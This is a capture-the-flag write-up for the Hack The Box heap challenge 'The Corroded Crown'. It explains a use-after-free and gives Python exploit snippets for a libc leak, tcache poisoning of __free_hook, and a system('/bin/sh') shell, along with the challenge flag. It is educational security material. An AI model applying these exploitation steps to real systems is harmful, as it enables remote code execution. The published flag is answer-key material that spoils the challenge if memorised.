# The Corroded Crown — Writeup

**Challenge**: Pwn / Heap Exploitation  
**Architecture**: x86-64 ELF  
**Libc**: Ubuntu glibc 2.31 (`2.31-0ubuntu9.17`)  
**Protections**: PIE, Full RELRO, stack canary, executable stack  
**Flag**: `HTB{th3_cr0wn_h45_b33n_p01s0n3d_638e7f7fe275d3a76a55d2c461ea5099}`

---

## Overview

The service implements a 64-slot heap manager with four operations:

1. Forge — allocate a relic.
2. Inscribe — write into a relic.
3. Inspect — print a relic.
4. Destroy — free a relic.

Destroy clears an `active` flag but leaves the freed pointer and size in the
global slot. Inscribe and Inspect validate the index but never check that flag.
This produces both a use-after-free read and a use-after-free write.

The exploit uses the two primitives in sequence:

```text
UAF read  -> unsorted-bin libc leak
UAF write -> tcache poisoning
           -> allocation at __free_hook - 8
           -> __free_hook = system
           -> free("/bin/sh")
```

## Initial Triage

The binary is small, dynamically linked, and not stripped:

```text
ELF 64-bit LSB pie executable, x86-64
Interpreter: ./glibc/ld-linux-x86-64.so.2
```

The relevant mitigations are:

| Mitigation | State | Consequence |
|------------|-------|-------------|
| PIE | Enabled | Binary addresses require a leak if used |
| Full RELRO | Enabled | GOT overwrite is unavailable |
| Canary | Present | Irrelevant to the heap-only route |
| Executable stack | Yes | Not needed |

The challenge includes its matching loader and glibc 2.31. That glibc version
still has `__free_hook` and predates tcache safe-linking.

## Relic Slot Structure

GhidraMCP identified the global `relic` table at PIE-relative address `0x4040`.
It is 1024 bytes, giving 64 entries of 16 bytes each:

```c
struct relic_slot {
    void *data;          // +0x0
    int size;            // +0x8
    unsigned char active;// +0xc
};
```

Ghidra XREFs to the three fields were found at rebased addresses:

```text
pointer: 0x104040
size:    0x104048
active:  0x10404c
```

The important functions are:

| Function | PIE-relative address | Purpose |
|----------|----------------------|---------|
| `forge_relic` | `0x121c` | Allocate and initialize a slot |
| `inscribe_relic` | `0x139d` | Write `slot->size` bytes |
| `inspect_relic` | `0x14ba` | Print `slot->size` bytes |
| `destroy_relic` | `0x15b0` | Free an active slot |

## Root Cause

The decompiled Destroy logic is effectively:

```c
if (slot->active == 1) {
    free(slot->data);
    slot->active = 0;
}
```

It does not clear `slot->data` or `slot->size`.

Inscribe then uses the stale values without checking `active`:

```c
read(0, slot->data, slot->size);
```

Inspect has the same issue:

```c
write(1, slot->data, slot->size);
```

Therefore a destroyed slot remains a read/write view over freed heap memory.

## Stage 1: Unsorted-Bin Libc Leak

A `0x500` request is larger than the tcache range. A small allocated guard is
placed after it so the freed large chunk cannot consolidate with the top chunk:

```python
forge(io, 0, 0x500)
forge(io, 1, 0x20)  # guard
destroy(io, 0)
leak = inspect(io, 0, 0x500)
arena_fd = u64(leak[:8])
```

After the free, the first two words of the old user area are the unsorted-bin
`fd` and `bk` pointers. Repeated local verification against
`/proc/<pid>/maps` established the exact relationship for the supplied libc:

```text
unsorted fd = libc base + 0x1ecbe0
```

The remote libc base is therefore:

```python
libc.address = arena_fd - 0x1ECBE0
```

The bundled libc symbol offsets used later are:

```text
system:       0x52290
__free_hook:  0x1eee48
```

## Stage 2: Tcache Poisoning

The exploit next allocates two chunks in the same `0x90` chunk-size class:

```python
forge(io, 2, 0x80)
forge(io, 3, 0x80)
destroy(io, 2)
destroy(io, 3)
```

The tcache list is now:

```text
slot 3 chunk -> slot 2 chunk -> NULL
count = 2
```

Using stale slot 3, its forward pointer is overwritten with the desired
allocation target:

```python
inscribe(io, 3, p64(poison_target))
```

Two chunks are necessary. With only one cached chunk, the first allocation
would decrement the tcache count to zero. The following `malloc` would ignore
the poisoned head pointer and use another allocator path. With a count of two,
the first allocation leaves the count at one, so the second consumes the
poisoned address.

## The Alignment Detail

In this libc build:

```text
__free_hook offset = 0x1eee48
```

The hook itself ends in `0x8` and is not 16-byte aligned. Returning it directly
as a tcache entry would fail the allocator alignment check.

The target is moved back eight bytes:

```python
free_hook = libc.sym["__free_hook"]
poison_target = free_hook - 8
```

`__free_hook - 8` is 16-byte aligned. The overlapping allocation is filled with
eight padding bytes followed by the `system` address:

```python
forge(io, 4, 0x80)  # consume the genuine cached chunk
forge(io, 5, 0x80)  # returns __free_hook - 8
inscribe(io, 5, b"A" * 8 + p64(libc.sym["system"]))
```

This makes:

```text
__free_hook = system
```

## Stage 3: Trigger

An active relic is populated with a NUL-terminated shell command:

```python
forge(io, 6, 0x20)
inscribe(io, 6, b"/bin/sh\x00")
```

Destroying it calls:

```c
free("/bin/sh")
```

Because `__free_hook` now points to `system`, this becomes:

```c
system("/bin/sh")
```

The exploit must not wait for the normal Destroy success message at this point.
The hooked `free` is blocked inside the spawned shell, so the solver sends the
Destroy index and immediately starts interacting with that shell.

## Verification

The solver was first run locally with the supplied loader and libc:

```bash
source ~/reversing-env/bin/activate
python3 RE-Targets/the_corroded_crown/artifacts/solver_01_uaf_unsorted_tcache_hook.py
```

The local shell returned the deterministic marker:

```text
CORRODED_CROWN_PWNED
```

Remote execution:

```bash
source ~/reversing-env/bin/activate
python3 RE-Targets/the_corroded_crown/artifacts/solver_01_uaf_unsorted_tcache_hook.py REMOTE
```

Two independent remote connections returned the same flag:

```text
HTB{th3_cr0wn_h45_b33n_p01s0n3d_638e7f7fe275d3a76a55d2c461ea5099}
```

## Solver

The complete verified exploit is saved at:

```text
artifacts/solver_01_uaf_unsorted_tcache_hook.py
```

Its SHA256 is:

```text
96ff2e0dcb35939dbcac70c49993bbd8f759ac26ee9c130c608dacbca0793a2e
```

The challenge binary and supplied libc were never modified.
